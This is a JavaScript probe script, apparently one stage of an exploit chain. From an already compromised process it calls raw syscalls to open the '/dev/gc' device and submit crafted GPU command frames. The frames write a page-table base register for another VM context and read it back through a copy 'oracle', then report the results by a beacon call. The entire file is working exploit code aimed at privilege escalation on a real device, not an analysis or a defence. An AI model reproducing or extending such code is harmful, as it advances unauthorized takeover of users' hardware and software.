// probe299 — did SET_CONFIG_REG actually commit? Target vmid1 PT base 0x28ed
// (0x28ed = 5, unprogrammed, per probe293). Readback uses the proven COPY_DATA
// -> 0x226e -> 0x40108129 path. Round 3 copies a *known* register (0x2985 = 1)
// so we can tell "frame stopped executing" apart from "write was ignored".
// R0: open
// R1: frame SET_CONFIG_REG 0x28ed = 0x64de0005      (dangerous-free target)
// R2: close
// R3: frame COPY_DATA 0x2985 -> 0x226e, oracle read (expect 0x1)
// R4: close
// R5: frame COPY_DATA 0x28ed -> 0x226e, oracle read (expect 0x64de0005 if SET took)
globalThis.POC_ROUNDS = 6;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let setr = -2, frA = -2, frB = -2, clA = -2, clB = -2, valA = 0, valB = 0, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function ibtail(F) {
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
}
function setframe(src) {
  zero(F);
  ibtail(F);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); // COPY_DATA, 6 dw
  write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, src);        // src register
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e); // dst = oracle low
  write32(F + 0x1c, 0x00000000);
}
function setset(reg, value) {
  zero(F);
  ibtail(F);
  write32(F + 0x04, 0xc0016800); // SET_CONFIG_REG, 2 dw
  write32(F + 0x08, reg - 0x2000);
  write32(F + 0x0c, value);
  write32(F + 0x10, 0xc0031000); // NOP count3 absorbs forced idx10
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    setset(0x28ed, 0x64de0005);
    return [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'set' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2 || R === 4) {
    return [{ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' + R }, { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) {
    setframe(0x2985);
    return [
      { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copyA' },
      { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'readA' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  setframe(0x28ed);
  return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copyB' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'readB' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) { setr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); }
  else if (R === 2) { clA = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); }
  else if (R === 4) { clB = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); }
  else if (R === 3) {
    frA = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
    valA = Number((u64(ro) >> 8n) & 0xffffffffn);
  } else {
    frB = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
    valB = Number((u64(ro) >> 8n) & 0xffffffffn);
  }
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return R + 1 >= 6;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P299', `fd=${fd}|set=${setr}|closeA=${clA}|copyA=${frA}|ap=${h(valA)}|closeB=${clB}|copyB=${frB}|pt=${h(valB)}|e${e}`);
}
